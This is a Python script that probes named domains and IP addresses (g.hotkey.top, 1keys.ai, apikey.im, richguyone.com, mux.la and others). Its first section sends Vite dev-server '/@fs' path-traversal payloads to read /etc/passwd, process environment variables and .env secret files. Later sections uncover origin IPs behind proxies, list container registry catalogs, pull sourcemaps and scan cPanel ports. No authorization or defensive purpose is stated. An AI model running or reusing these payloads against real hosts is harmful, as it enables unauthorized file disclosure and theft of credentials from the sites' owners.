#!/usr/bin/env python3
import subprocess, re, json

def sh(args, timeout=25):
    try:
        p = subprocess.run(args, capture_output=True, timeout=timeout)
        return p.returncode, p.stdout[:200000], p.stderr[:2000]
    except Exception as e:
        return -1, b"", repr(e).encode()

def curl(url, extra=None, timeout=15):
    a = ["curl", "-sS", "-k", "-m", str(timeout), "-D", "-", "-o", "-", "-A",
         "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"]
    if extra: a += extra
    a += [url]
    rc, out, err = sh(a, timeout=timeout+8)
    if rc != 0 and not out:
        return rc, None, None, err.decode("utf-8", "replace")[:120]
    txt = out.decode("utf-8", "replace")
    i = txt.find("\r\n\r\n")
    hdr, bdy = ("", txt)
    if i >= 0: hdr, bdy = txt[:i], txt[i+4:]
    m = re.search(r'HTTP/[\d.]+ (\d+)', hdr)
    code = m.group(1) if m else "?"
    return code, hdr, bdy, ""

def title(body):
    if not body: return ""
    m = re.search(r'<title[^>]*>(.*?)</title>', body, re.S | re.I)
    return m.group(1).strip()[:80] if m else ""

def srv(hdr):
    if not hdr: return ""
    m = re.search(r'(?im)^server:\s*(.+)$', hdr)
    return m.group(1).strip()[:40] if m else ""

def line(tag, code, hdr, body, err=""):
    if hdr is None:
        print(f"{tag} -> ERR {err}", flush=True)
    else:
        print(f"{tag} -> {code} len={len(body)} srv={srv(hdr)} title={title(body)!r} snip={body[:100].replace(chr(10),' ')!r}", flush=True)

print("===== A. g.hotkey.top Vite dev server =====", flush=True)
for p in ["/", "/@vite/client", "/src/main.js", "/package.json", "/src/", "/__vite_ping"]:
    code, hdr, body, err = curl("https://g.hotkey.top" + p, timeout=15)
    line("g" + p, code, hdr, body, err)
    if p == "/src/main.js" and body:
        print("  main.js sourceMappingURL present:", "sourceMappingURL" in body, "len", len(body), flush=True)
        m = re.search(r'sourceMappingURL=(.{0,120})', body)
        if m: print("  smu:", m.group(1)[:120], flush=True)
        print("  imports sample:", re.findall(r'from\s+[\'"]([^\'"]+)[\'"]', body)[:12], flush=True)
        print("  api paths sample:", sorted(set(re.findall(r'/api/[A-Za-z0-9_/{}-]+', body)))[:40], flush=True)

vite_paths = [
    "/@fs/etc/passwd", "/@fs/etc/passwd?raw", "/@fs/etc/passwd?import&raw",
    "/@fs/etc/passwd?raw??", "/@fs/etc/passwd?import&raw??", "/@fs/etc/passwd?inline&import",
    "/@fs/proc/1/environ?raw", "/@fs/proc/1/environ?raw??", "/@fs/proc/self/environ?raw",
    "/@fs/app/.env?raw", "/@fs/app/.env?raw??", "/@fs/app/.env",
    "/@fs/root/.env?raw", "/@fs/opt/app/.env?raw", "/@fs/etc/hostname?raw", "/@fs/srv/app/.env?raw",
    "/.env?raw", "/.env?raw??", "/.env", "/package.json?raw", "/src/main.js?raw",
    "/@vite/env", "/node_modules/.vite/deps/_metadata.json",
]
for p in vite_paths:
    code, hdr, body, err = curl("https://g.hotkey.top" + p, timeout=15)
    line("vite " + p, code, hdr, body, err)
    if code == "200" and body and ("passwd" in p or "environ" in p or ".env" in p):
        print("   BODY:", body[:300].replace("\n", "\\n"), flush=True)

print("\n===== B. origin vhost probes (curl --resolve) =====", flush=True)
IPS = {
    "162.35.56.10": ["1keys.ai", "apikey.im", "richguyone.com", "g.hotkey.top"],
    "38.145.218.130": ["1keys.ai", "apikey.im", "richguyone.com", "g.hotkey.top"],
    "38.145.220.252": ["1keys.ai", "apikey.im", "richguyone.com", "g.hotkey.top"],
    "47.88.78.218": ["1keys.ai", "apikey.im", "richguyone.com", "g.hotkey.top"],
    "193.112.173.152": ["1keys.ai", "supplier.hotkey.top", "richguyone.com"],
    "205.209.110.82": ["g.hotkey.top", "ast0.hotkey.top", "1keys.ai"],
}
for ip, hosts in IPS.items():
    for h in hosts:
        code, hdr, body, err = curl(f"https://{h}/", extra=["--resolve", f"{h}:443:{ip}"], timeout=12)
        line(f"https {ip} Host={h}", code, hdr, body, err)
    code, hdr, body, err = curl("http://1keys.ai/", extra=["--resolve", "1keys.ai:80:" + ip], timeout=10)
    line(f"http  {ip} Host=1keys.ai", code, hdr, body, err)

print("\n===== C. container registry mux.la =====", flush=True)
for url in ["https://docker-registry.mux.la/v2/", "https://docker-registry.mux.la/v2/_catalog",
            "https://registry.mux.la/v2/", "https://registry.mux.la/v2/_catalog"]:
    code, hdr, body, err = curl(url, timeout=12)
    line(url, code, hdr, body, err)
    if hdr:
        for l in hdr.splitlines():
            if "auth" in l.lower() or "docker-distribution" in l.lower():
                print("   ", l.strip()[:200], flush=True)
for url in ["http://47.88.78.218:5000/v2/", "http://47.88.78.218:5000/v2/_catalog", "https://47.88.78.218:5000/v2/"]:
    code, hdr, body, err = curl(url, timeout=10)
    line(url, code, hdr, body, err)

print("\n===== D. docs.mux.la pages =====", flush=True)
for p in ["/", "/guide/getting-started", "/guide/getting-started.html", "/clients/claude-code", "/clients/codex"]:
    code, hdr, body, err = curl("https://docs.mux.la" + p, timeout=15)
    line("docs" + p, code, hdr, body, err)
    if code == "200" and body:
        hits = sorted(set(re.findall(r'https?://[A-Za-z0-9._/:%-]+', body)))
        gh = [h for h in hits if "github" in h or "gitee" in h or "gitlab" in h]
        print("   gh links:", gh[:10], flush=True)
        em = sorted(set(re.findall(r'[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}', body)))
        print("   emails:", em[:10], flush=True)
        print("   assets:", sorted(set(re.findall(r'href="(/assets/[^"]+)"', body)))[:8], flush=True)

print("\n===== E. richguyone.com Next.js chunks / sourcemaps =====", flush=True)
code, hdr, body, err = curl("https://richguyone.com/", timeout=20)
line("richguyone /", code, hdr, body, err)
if body:
    js = sorted(set(re.findall(r'/_next/static/[^"\']+\.js', body)))
    print("  js chunks:", len(js), js[:20], flush=True)
    for j in js[:12]:
        c2, h2, b2, e2 = curl("https://richguyone.com" + j, timeout=15)
        print(f"  chunk {j} -> {c2} len={len(b2 or '')} sourceMappingURL={'sourceMappingURL' in (b2 or '')}", flush=True)
        if c2 == "200":
            c3, h3, b3, e3 = curl("https://richguyone.com" + j + ".map", timeout=15)
            print(f"    map {j}.map -> {c3} len={len(b3 or '')}", flush=True)
    m = re.search(r'/_next/static/([A-Za-z0-9_-]+)/_buildManifest\.js', body)
    print("  buildManifest ref:", m.group(0) if m else None, flush=True)

print("\n===== F. npm search (ungated runner) =====", flush=True)
for q in ["1keys", "hotkey.top", "mux.la", "harmonysteep", "richguyone", "apikey.im"]:
    u = "https://registry.npmjs.org/-/v1/search?text=" + q.replace(" ", "%20") + "&size=5"
    code, hdr, body, err = curl(u, timeout=15)
    try:
        j = json.loads(body)
        print(f"npm '{q}' total={j.get('total')} names={[o['package']['name'] for o in j.get('objects',[])]}", flush=True)
    except Exception as e:
        print(f"npm '{q}' -> {code} {str(body)[:120]}", flush=True)

print("\n===== G. LoafHosts cPanel ports on 205.209.110.82 =====", flush=True)
for p in ["2082", "2083", "2086", "2087", "2095", "2096", "2080", "8443"]:
    for sch in ["http", "https"]:
        code, hdr, body, err = curl(f"{sch}://205.209.110.82:{p}/", timeout=8)
        line(f"{sch} 205.209.110.82:{p}", code, hdr, body, err)

print("\n===== H. misc owner hosts =====", flush=True)
for h in ["test.apikey.im", "portal.apikey.im", "mail.apikey.im", "new.1keys.ai", "api.1keys.ai", "www.1keys.ai"]:
    code, hdr, body, err = curl(f"https://{h}/", timeout=12)
    line("misc " + h, code, hdr, body, err)

print("\nDONE", flush=True)
